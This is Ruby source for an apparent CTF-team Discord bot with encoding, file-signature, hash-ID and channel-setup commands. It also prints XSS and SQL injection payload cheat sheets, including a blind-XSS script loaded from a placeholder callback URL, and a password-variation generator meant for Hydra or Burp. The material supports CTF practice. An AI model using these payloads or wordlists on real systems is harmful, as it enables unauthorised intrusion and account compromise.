bot.message(content: '!xss') do |event|
  event.respond <<~PAYLOADS
    ```javascript
    // [ XSS PAYLOAD CHEATSHEET ]
    // Common vectors for CTF challenges
    
    // 1. Standard
    <script>alert('XSS')</script>
    
    // 2. Image Error (No script tag needed)
    <img src=x onerror=alert(1)>
    
    // 3. SVG (Bypasses some filters)
    <svg/onload=alert(1)>
    
    // 4. Polyglot (Breaking out of attributes)
    javascript:/*--></title></style></textarea></script></xmp><svg/onload='+/"/+/onmouseover=1/+/[*/[]/+alert(1)//'>
    
    // 5. Blind XSS Callback (Edit URL)
    <script src="http://YOUR_COLLABORATOR_URL"></script>
    ```
  PAYLOADS
end

# Trigger: "!sqli" (SQL Injection Cheatsheet)
bot.message(content: '!sqli') do |event|
  event.respond <<~PAYLOADS
    ```sql
    -- [ SQL INJECTION VECTORS ]
    -- Useful for Login Bypass & Union Checks
    
    -- 1. Login Bypass (Auth Header)
    ' OR 1=1 --
    " OR 1=1 --
    admin' --
    
    -- 2. Union Based (Check column count)
    ' UNION SELECT 1,2,3 --
    ' UNION SELECT NULL,NULL,NULL --
    
    -- 3. Blind / Time Based
    ' AND SLEEP(5) --
    '; WAITFOR DELAY '0:0:5' --
    
    -- 4. Database Version
    ' UNION SELECT @@version --  (MySQL/MSSQL)
    ' UNION SELECT version() --  (PostgreSQL)
    ```
  PAYLOADS
end

# Trigger: "!genpass <keyword> <year>" (Custom Wordlist Generator)
# Usage: !genpass ctf 2025
# Creates variations for you to try in manual brute-forcing
bot.message(start_with: '!genpass') do |event|
  parts = event.content.split(' ')
  word = parts[1]
  year = parts[2] || Time.now.year.to_s

  if word.nil?
    event.respond "`[#{irc_time}] *** SYNTAX ERROR: Usage !genpass <word> [year]`"
  else
    # Simple permutation logic
    variations = [
      "#{word}",
      "#{word}#{year}",
      "#{word}_#{year}",
      "#{word}!#{year}",
      "#{year}#{word}",
      "#{word.capitalize}#{year}",
      "#{word.upcase}#{year}",
      "#{word}123",
      "#{word}!",
      "#{word}."
    ]

    event.respond <<~OUTPUT
      ```ini
      [ WORDLIST GENERATOR ]
      [ TARGET ] #{word}
      ----------------------------------------
      #{variations.join("\n")}
      ----------------------------------------
      > Copy these into Hydra or Burp Intruder.
      ```
    OUTPUT
  end
end

# Trigger: "!b64enc <text>"
bot.message(start_with: '!b64enc') do |event|
  input = event.content.sub('!b64enc ', '')
  encoded = Base64.strict_encode64(input)
  event.respond "`[#{irc_time}] [ENCODED] #{encoded}`"
end

# Trigger: "!b64dec <text>"
bot.message(start_with: '!b64dec') do |event|
  input = event.content.sub('!b64dec ', '')
  begin
    decoded = Base64.strict_decode64(input)
    event.respond "`[#{irc_time}] [DECODED] #{decoded}`"
  rescue ArgumentError
    event.respond "`[#{irc_time}] *** ERROR: Invalid Base64 string.`"
  end
end

# Trigger: "!rot13 <text>"
bot.message(start_with: '!rot13') do |event|
  input = event.content.sub('!rot13 ', '')
  # Ruby's built-in tr method does ROT13 easily
  result = input.tr('A-Za-z', 'N-ZA-Mn-za-m')
  event.respond "`[#{irc_time}] [ROT13] #{result}`"
end

bot.message(start_with: '!hex') { |e| e.respond "`#{e.content.sub('!hex ', '').unpack1('H*')}`" }
bot.message(start_with: '!unhex') { |e| e.respond "`#{[e.content.sub('!unhex ', '').strip].pack('H*')}`" rescue e.respond "`Error`" }
bot.message(start_with: '!urlenc') { |e| e.respond "`#{CGI.escape(e.content.sub('!urlenc ', ''))}`" }
bot.message(start_with: '!urldec') { |e| e.respond "`#{CGI.unescape(e.content.sub('!urldec ', ''))}`" }

# Trigger: "!magic <hex>" (Identify file headers)
bot.message(start_with: '!magic') do |event|
  hex = event.content.sub('!magic ', '').strip.upcase
  
  # A mini database of common file signatures
  signatures = {
    '89504E47' => 'PNG Image',
    'FFD8FF'   => 'JPEG Image',
    '25504446' => 'PDF Document',
    '504B0304' => 'ZIP Archive / DOCX / APK',
    '7F454C46' => 'ELF Binary (Linux Executable)',
    '4D5A'     => 'DOS MZ (Windows Executable)',
    '1F8B'     => 'GZIP Archive'
  }

  result = "Unknown Format"
  signatures.each do |sig, type|
    if hex.start_with?(sig)
      result = type
      break
    end
  end

  event.respond <<~OUTPUT
    ```ini
    [ FORENSIC ANALYSIS ]
    [ INPUT  ] #{hex}
    [ RESULT ] #{result}
    ```
  OUTPUT
end

bot.message(start_with: '!id') do |e|
  t = e.content.sub('!id ', '').strip; l = t.length
  ts = []; ts<<"MD5" if l==32; ts<<"SHA1" if l==40; ts<<"Base64" if t.match?(/^[A-Za-z0-9+\/=]+$/) && l%4==0
  e.respond "```\nPossible: #{ts.join(', ')}\n```"
end

# Trigger: "!init <ctf_name>"
bot.message(start_with: '!init') do |event|
  # Only allow admins to do this (Checks if user has Manage Channels permission)
  if event.user.permission?(:manage_channels)
    ctf_name = event.content.sub('!init ', '')
    ctf_name = "New-CTF" if ctf_name.strip.empty?

    status = event.respond "`[#{irc_time}] *** INITIALIZING WORKSPACE FOR: #{ctf_name}...`"
    
    server = event.server
    
    # Create a Category
    category = server.create_channel(ctf_name, 4) # 4 = Category Type
    
    # Create standard CTF channels inside that category
    ['general', 'web', 'crypto', 'pwn', 'rev', 'forensics', 'misc'].each do |chan|
      server.create_channel(chan, 0, parent: category) # 0 = Text Channel
    end

    safe_delete(status)
    event.respond "`[#{irc_time}] *** WORKSPACE DEPLOYED. GOOD LUCK, TEAM.`"
  else
    event.respond "`[#{irc_time}] *** ACCESS DENIED: Insufficient Privileges.`"
  end
end

# Trigger: "!nuke <ctf_name>" (Delete a Category and its channels)
bot.message(start_with: '!nuke') do |event|
  # 1. SECURITY CHECK: Only allow Admins/Mods
  unless event.user.permission?(:manage_channels)
    event.respond "`[#{irc_time}] *** ACCESS DENIED: Nuclear launch codes required (Admin Perms).`"
    next
  end

  target_name = event.content.sub('!nuke ', '').strip

  if target_name.empty?
    event.respond "`[#{irc_time}] *** SYNTAX ERROR: Usage !nuke <category_name>`"
  else
    # 2. Find the Category
    # We search the server's categories for one that matches the name
    target_category = event.server.categories.find { |c| c.name.downcase == target_name.downcase }

    if target_category.nil?
      event.respond "`[#{irc_time}] *** TARGET MISSING: No category found matching '#{target_name}'.`"
    else
      # 3. THE DESTRUCTION LOOP
      event.respond "`[#{irc_time}] *** WARNING: DESTRUCT SEQUENCE INITIATED FOR '#{target_name.upcase}'...`"
      
      # Step A: Delete all channels inside the category
      target_category.children.each do |channel|
        # Safety: If you are typing inside the channel being deleted, don't crash the script
        if channel.id == event.channel.id
          # We skip deleting the current channel for a split second so we can send the final message
          next 
        end
        channel.delete
      end

      # Step B: Delete the Category itself
      # Note: If we are inside the category, this will delete the channel we are talking in!
      is_suicide_mission = (event.channel.parent_id == target_category.id)
      
      target_category.delete

      # Step C: Delete the channel we are standing in (if it was skipped earlier)
      if is_suicide_mission
         # Wait 2 seconds so the user sees the previous message, then delete the final channel
         sleep 2
         event.channel.delete
      else
         event.respond "`[#{irc_time}] *** CONFIRMED: Workspace '#{target_name.upcase}' has been sanitized.`"
      end
    end
  end
end

bot.run
